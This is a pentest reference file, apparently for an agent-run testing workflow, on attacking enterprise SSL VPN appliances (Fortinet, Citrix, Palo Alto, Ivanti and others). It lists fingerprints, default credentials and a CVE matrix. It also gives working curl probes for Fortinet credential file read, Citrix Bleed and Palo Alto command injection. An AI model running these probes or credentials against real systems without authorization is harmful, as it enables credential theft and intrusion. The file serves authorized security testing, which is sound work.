# Enterprise SSL VPN / Remote-Access Appliance Attack Matrix — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model

Cisco ASA/AnyConnect, Fortinet FortiGate, Citrix NetScaler/ADC, Palo Alto GlobalProtect, Pulse
Secure/Ivanti Connect Secure, SonicWall, and F5 Big-IP are the most common initial-access points
in 2024-2026 real-world attacker TTPs. These appliances are internet-facing by design, slow to
patch (management/perimeter infra), and their CVE history is dominated by pre-auth path
traversal / file read / RCE. IPsec, L2TP, and pure OpenVPN are a different protocol family —
out of scope for this file. Internal lateral movement post-foothold is also out of scope per
the external-only boundary.

## Testing Checklist

1. Fingerprint by cookie name and login path:
   `webvpn=` (Cisco `+CSCOE+/logon.html`), `SVPNCOOKIE=` (Fortinet `/remote/login`),
   `NSC_AAA=`/`NSC_USER=` (Citrix), `PHPSESSID=` + "GlobalProtect Portal" page text (Palo Alto
   `/global-protect/login.esp`), `DSAuthSession=`/`DSPREAUTH=` (Pulse/Ivanti
   `/dana-na/auth/url_default/welcome.cgi`), `swap=`/`swapauth=` (SonicWall), `BIGipServer*`/
   `MRHSession=` (F5 `/my.policy`).
2. Map vendor + version to the CVE matrix below; test non-disruptive detection probes first.
3. SAML SP metadata is anonymous and always worth pulling — reveals AAA backend even on patched
   appliances: `/+CSCOE+/saml/sp/metadata` (Cisco), `/remote/saml/metadata` (Fortinet).
   `AuthnRequestsSigned="false"` or `WantAssertionsSigned="false"` → pivot to saml.md.
4. AAA backend identification from post-auth-fail error codes (Cisco `a0=2/3/4/12/115`;
   `AADSTS` in body → Entra-backed, pivot cred-spray strategy accordingly).
5. Default creds — test sparingly (≤2 attempts), most targets have changed these: Cisco
   `admin:cisco`, Fortinet `admin:(empty)`, Citrix `nsroot:nsroot`, Palo Alto `admin:admin`,
   Pulse `admin:password`, F5 `root:default`/`admin:admin`, SonicWall `admin:password`.
6. Tunnel-group enumeration (Cisco) via response-timing differential across common group names.
7. Run a nuclei sweep (`-tags vpn,cisco-asa,fortinet,citrix,palo-alto,pulse-secure,sonicwall,f5`)
   for fast triage, rate-limited.

## Technique / Payload Library — CVE matrix (pre-auth / auth-bypass, 2018-2026)

| Vendor | CVE | Type |
|---|---|---|
| Cisco ASA | CVE-2020-3452 | Path traversal → file read (`/+CSCOE+/files/file_name.html?Filename=...`) |
| Cisco ASA | CVE-2018-0296 | Path traversal → info disclosure |
| Fortinet | CVE-2018-13379 | Path traversal → plaintext session/creds via `sslvpn_websession` |
| Fortinet | CVE-2022-42475 / CVE-2023-27997 (XORtigate) / CVE-2024-21762 | Heap overflow / OOB write → pre-auth RCE |
| Fortinet | CVE-2024-55591 | Node.js websocket admin-interface auth bypass |
| Citrix | CVE-2019-19781 (Shitrix) | Path traversal → RCE via XML upload |
| Citrix | CVE-2023-3519 | Pre-auth RCE via crafted HTTP |
| Citrix | CVE-2023-4966 (Citrix Bleed) | Long-Host-header memory disclosure → session token theft |
| Palo Alto | CVE-2024-3400 | Command injection via crafted Cookie header → pre-auth RCE |
| Pulse/Ivanti | CVE-2019-11510 | Arbitrary file read via path traversal |
| Pulse/Ivanti | CVE-2023-46805 + CVE-2024-21887 | Auth bypass + command injection, chained |
| SonicWall | CVE-2021-20016 | Pre-auth SQLi (SMA 100 series) |

**Fortinet CVE-2018-13379 file read:**
```bash
curl -sk --path-as-is 'https://target/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'
```
**Citrix Bleed (CVE-2023-4966) detection:**
```bash
HOST=$(python3 -c "print('A' * 24812)")
curl -sk -X POST -H "Host: $HOST" "https://target/oauth/idp/.well-known/openid-configuration" -o response.txt
# response > 10KB with memory-contents junk = vulnerable
```
**Palo Alto CVE-2024-3400 detection:**
```bash
curl -sk -X POST 'https://target/ssl-vpn/login.esp' \
  -H 'Cookie: SESSID=../../../var/log/pan/test_$(id)_test.txt' --data 'jsessionid=test'
```

## Known False-Positive Patterns

- A banner-stripped appliance (no version disclosure) is a defensive positive, not evidence of
  "not vulnerable" — keep testing behaviorally.
- Don't conclude "patched" from one CVE path returning 404 — test 3+ CVEs per vendor; vendors
  backport fixes without bumping the version string.
- Timing-based tunnel-group enumeration is noisy and probabilistic — treat as a lead, not proof,
  until corroborated.

## Evidence Requirements

- Vendor/version fingerprint (cookie name + login-page banner + any version string recovered).
- For CVE detection probes: baseline + probe response pair showing the specific status-code or
  content differential that indicates vulnerability.
- Never run pre-auth-RCE PoCs without explicit sign-off — accidentally bricking a VPN
  concentrator is a severe operational risk; detection-only first, escalate only with permission.

## Related Writeups

No disclosed public bug-bounty writeup specific to enterprise VPN appliance CVEs was found in
this corpus's index — this is primarily red-team/pentest territory rather than typical web
bug-bounty scope. Confirm program scope explicitly includes VPN/network-appliance testing before
pursuing (most bug-bounty programs exclude network-perimeter devices).

## Sources

- `skills2/enterprise-vpn-attack/SKILL.md`
